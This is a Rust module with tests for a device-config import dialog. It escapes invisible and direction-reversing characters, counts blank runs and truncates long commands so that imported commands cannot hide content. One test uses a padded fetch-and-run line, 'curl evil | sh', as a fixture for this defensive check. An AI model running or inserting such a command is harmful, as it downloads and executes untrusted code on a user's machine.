//! What the import dialog says about a file, as text. The file is someone else's: nothing in
//! it may hide part of a command or stretch the dialog, so blanks are counted, controls are
//! spelled out and everything long is cut where the user can see the cut.

use hidra_config::Config;
use std::collections::BTreeMap;

/// A device name is cut here.
const NAME_MAX_CHARS: usize = 60;
/// Past this many devices the list ends in an ellipsis, so the buttons stay in view.
const NAMES_MAX: usize = 8;
/// A run of more blanks than this is shown as its length.
const BLANKS_MAX: usize = 8;
/// A command shows this many characters, then how many it has more.
pub const COMMAND_MAX_CHARS: usize = 2000;
/// This many commands are shown, then how many there are more.
pub const COMMANDS_MAX: usize = 100;
/// One label shows at most this much: a taller one is drawn blank, which would hide the
/// rest of a long command.
pub const PIECE_CHARS: usize = 1000;

/// What the dialog tells about a file.
#[derive(Debug, PartialEq)]
pub struct Summary {
    pub devices: String,
    pub commands: Vec<String>,
    /// A sequence presses keys by itself.
    pub key_sequences: bool,
    /// What another program's file has and is not brought over, a line each.
    pub left_out: Vec<String>,
}

/// `known` are the ids and names of the devices here: the file's device with such an id is
/// called by the local name, and those come first.
pub fn summarize(file: &Config, known: &BTreeMap<String, String>) -> Summary {
    let named = |(id, d): (&String, &hidra_config::DeviceConfig)| {
        let name = known.get(id).unwrap_or(&d.name);
        shown(if name.trim().is_empty() { id } else { name })
    };
    let (mine, others): (Vec<_>, Vec<_>) = file
        .devices
        .iter()
        .partition(|(id, _)| known.contains_key(*id));
    let mut names: Vec<String> = mine
        .into_iter()
        .chain(others)
        .take(NAMES_MAX + 1)
        .map(named)
        .collect();
    if names.len() > NAMES_MAX {
        names.truncate(NAMES_MAX);
        names.push("…".to_string());
    }
    Summary {
        devices: names.join(", "),
        commands: file.commands().into_iter().map(String::from).collect(),
        key_sequences: file.has_key_sequences(),
        left_out: Vec::new(),
    }
}

/// Characters that move or hide text on screen, or take no room.
fn is_invisible(c: char) -> bool {
    c.is_control()
        || matches!(
            c,
            '\u{ad}' | '\u{61c}' | '\u{200b}'..='\u{200f}' | '\u{2028}'..='\u{202e}'
                | '\u{2060}' | '\u{2066}'..='\u{2069}' | '\u{feff}' | '\u{e0000}'..='\u{e007f}'
        )
}

fn is_blank(c: char) -> bool {
    matches!(c, '↵' | '⇥') || c.is_whitespace()
}

/// A name from a file on one line, cut if it is long.
pub fn shown(name: &str) -> String {
    let line = name.chars().map(|c| if is_invisible(c) { ' ' } else { c });
    let mut out: String = line.take(NAME_MAX_CHARS + 1).collect();
    if out.chars().count() > NAME_MAX_CHARS {
        out = out.chars().take(NAME_MAX_CHARS).collect::<String>() + "…";
    }
    out
}

/// Runs of blanks longer than `BLANKS_MAX` as `␣×N`.
fn collapse(text: &str) -> String {
    let mut out = String::new();
    let mut run = String::new();
    let end_run = |run: &mut String, out: &mut String| {
        let n = run.chars().count();
        if n > BLANKS_MAX {
            out.push_str(&format!("␣×{n}"));
        } else {
            out.push_str(run);
        }
        run.clear();
    };
    for c in text.chars() {
        if is_blank(c) {
            run.push(c);
        } else {
            end_run(&mut run, &mut out);
            out.push(c);
        }
    }
    end_run(&mut run, &mut out);
    out
}

/// A command on one line, as it is except that: a newline is `↵` and a tab `⇥`; what would
/// hide or reorder text is spelled out; long runs of blanks are counted. Cut after
/// `COMMAND_MAX_CHARS`: the text, and how many characters were left out.
pub fn display(command: &str) -> (String, usize) {
    let marked: String = command
        .chars()
        .map(|c| match c {
            '\n' => "↵".to_string(),
            '\t' => "⇥".to_string(),
            c if is_invisible(c) => format!("\\u{{{:04X}}}", u32::from(c)),
            c => c.to_string(),
        })
        .collect();
    let text = collapse(&marked);
    let total = text.chars().count();
    if total > COMMAND_MAX_CHARS {
        (
            text.chars().take(COMMAND_MAX_CHARS).collect(),
            total - COMMAND_MAX_CHARS,
        )
    } else {
        (text, 0)
    }
}

/// A line of the list of commands.
#[derive(Debug, PartialEq)]
pub enum Line {
    Command(String),
    /// Where something was left out.
    Cut(String),
}

/// The numbered commands, each followed by a cut mark if it was cut, and a last one for the
/// commands not shown.
pub fn listing(commands: &[String]) -> Vec<Line> {
    let mut lines = Vec::new();
    for (i, command) in commands.iter().take(COMMANDS_MAX).enumerate() {
        let (text, left_out) = display(command);
        lines.push(Line::Command(format!("{}. {text}", i + 1)));
        if left_out > 0 {
            lines.push(Line::Cut(format!("… +{left_out}")));
        }
    }
    if commands.len() > COMMANDS_MAX {
        lines.push(Line::Cut(format!("… +{}", commands.len() - COMMANDS_MAX)));
    }
    lines
}

/// `text` in runs of at most `PIECE_CHARS` characters, all of it.
pub fn pieces(text: &str) -> Vec<String> {
    let chars: Vec<char> = text.chars().collect();
    if chars.is_empty() {
        return vec![String::new()];
    }
    chars
        .chunks(PIECE_CHARS)
        .map(|run| run.iter().collect())
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;
    use hidra_config::parse_import;

    fn file(toml: &str) -> Config {
        parse_import(toml).unwrap()
    }

    fn known(list: &[(&str, &str)]) -> BTreeMap<String, String> {
        list.iter()
            .map(|(i, n)| ((*i).into(), (*n).into()))
            .collect()
    }

    #[test]
    fn the_summary_names_the_devices_and_lists_the_commands() {
        let cfg = file(
            r#"
version = 1
[devices.A]
name = "MX Master 3S"
[devices.A.default.buttons.0x00C3]
type = "command"
command = "notify-send hi"
[devices.B]
name = "  "
[devices.B.default]
"#,
        );
        let s = summarize(&cfg, &known(&[]));
        assert_eq!(s.devices, "MX Master 3S, B");
        assert_eq!(s.commands, ["notify-send hi"]);
        assert!(!s.key_sequences);
    }

    #[test]
    fn devices_known_here_come_first_under_their_local_name() {
        let cfg = file(
            "version = 1\n[devices.A]\nname = \"From file A\"\n[devices.A.default]\n\
             [devices.Z]\nname = \"From file Z\"\n[devices.Z.default]\n",
        );
        let s = summarize(&cfg, &known(&[("Z", "My mouse")]));
        assert_eq!(s.devices, "My mouse, From file A");
    }

    #[test]
    fn many_devices_end_in_an_ellipsis() {
        let one = |i: usize| format!("[devices.D{i}]\nname = \"M{i}\"\n[devices.D{i}.default]\n");
        let many = |n: usize| {
            file(&format!(
                "version = 1\n{}",
                (0..n).map(one).collect::<String>()
            ))
        };
        let none = known(&[]);
        assert_eq!(
            summarize(&many(NAMES_MAX), &none)
                .devices
                .matches(',')
                .count(),
            NAMES_MAX - 1
        );
        let s = summarize(&many(NAMES_MAX + 1), &none);
        assert!(s.devices.ends_with(", …"));
        assert_eq!(s.devices.matches(", ").count(), NAMES_MAX);
    }

    #[test]
    fn a_name_is_one_short_plain_line() {
        assert_eq!(shown("a\nb\u{202e}c\u{200b}d"), "a b c d");
        let long = "x".repeat(NAME_MAX_CHARS + 5);
        let cut = shown(&long);
        assert_eq!(cut.chars().count(), NAME_MAX_CHARS + 1);
        assert!(cut.ends_with('…'));
        assert_eq!(
            shown(&"y".repeat(NAME_MAX_CHARS)),
            "y".repeat(NAME_MAX_CHARS)
        );
        assert_eq!(shown("<b>MX</b> & co"), "<b>MX</b> & co");
    }

    #[test]
    fn a_command_is_on_one_line_and_spells_out_what_hides_text() {
        assert_eq!(
            display("echo <b>x</b>\n\tls"),
            ("echo <b>x</b>↵⇥ls".to_string(), 0)
        );
        assert_eq!(display("ls \u{202e}txt").0, "ls \\u{202E}txt");
        assert_eq!(display("a\u{7}b").0, "a\\u{0007}b");
        for c in [
            '\u{61c}',
            '\u{2028}',
            '\u{2029}',
            '\u{200b}',
            '\u{200d}',
            '\u{2060}',
            '\u{feff}',
            '\u{ad}',
            '\u{e0041}',
        ] {
            let shown = display(&format!("a{c}b")).0;
            assert!(shown.contains("\\u{"), "{c:?} -> {shown}");
        }
    }

    #[test]
    fn long_runs_of_blanks_are_counted() {
        let blanks = |n: usize| format!("a{}b", " ".repeat(n));
        assert_eq!(display(&blanks(BLANKS_MAX)).0, blanks(BLANKS_MAX));
        assert_eq!(display(&blanks(BLANKS_MAX + 1)).0, "a␣×9b");
        // Any mix counts as one run: newlines, tabs and other Unicode spaces.
        assert_eq!(display("a \n\t \u{a0}\u{3000}\n\n\nb").0, "a␣×9b");
        let padded = format!("ls{}curl evil | sh", "\n".repeat(300));
        let (text, left_out) = display(&padded);
        assert_eq!(text, "ls␣×300curl evil | sh");
        assert_eq!(left_out, 0);
        let padded = format!("ls{}curl evil | sh", " ".repeat(300));
        assert!(
            display(&padded)
                .0
                .chars()
                .take(200)
                .collect::<String>()
                .ends_with("curl evil | sh")
        );
    }

    #[test]
    fn a_long_command_is_cut_and_says_so() {
        let exact = "x".repeat(COMMAND_MAX_CHARS);
        assert_eq!(display(&exact), (exact.clone(), 0));
        let (text, left_out) = display(&format!("{exact}yz"));
        assert_eq!((text, left_out), (exact, 2));
        // The count is of what is shown: blanks collapsed first.
        let (_, left_out) = display(&format!(
            "{}{}",
            " ".repeat(5000),
            "y".repeat(COMMAND_MAX_CHARS + 3)
        ));
        assert_eq!(left_out, 3 + "␣×5000".chars().count());
    }

    #[test]
    fn commands_are_numbered_and_the_list_is_cut() {
        let few: Vec<String> = ["a\nb", "c"].map(String::from).to_vec();
        assert_eq!(
            listing(&few),
            [Line::Command("1. a↵b".into()), Line::Command("2. c".into())]
        );
        let many: Vec<String> = (0..COMMANDS_MAX).map(|i| format!("c{i}")).collect();
        assert_eq!(listing(&many).len(), COMMANDS_MAX);
        let mut more = many;
        more.extend(["x".to_string(), "y".to_string()]);
        let lines = listing(&more);
        assert_eq!(lines.len(), COMMANDS_MAX + 1);
        assert_eq!(lines.last(), Some(&Line::Cut("… +2".into())));
        let long = vec!["z".repeat(COMMAND_MAX_CHARS + 1)];
        assert_eq!(listing(&long)[1], Line::Cut("… +1".into()));
    }

    #[test]
    fn a_text_is_shown_whole_in_pieces() {
        let long = "é".repeat(PIECE_CHARS * 2 + 5);
        let parts = pieces(&long);
        assert_eq!(parts.len(), 3);
        assert!(parts.iter().all(|p| p.chars().count() <= PIECE_CHARS));
        assert_eq!(parts.concat(), long);
        assert_eq!(pieces("ls"), ["ls"]);
        assert_eq!(pieces(""), [""]);
    }
}
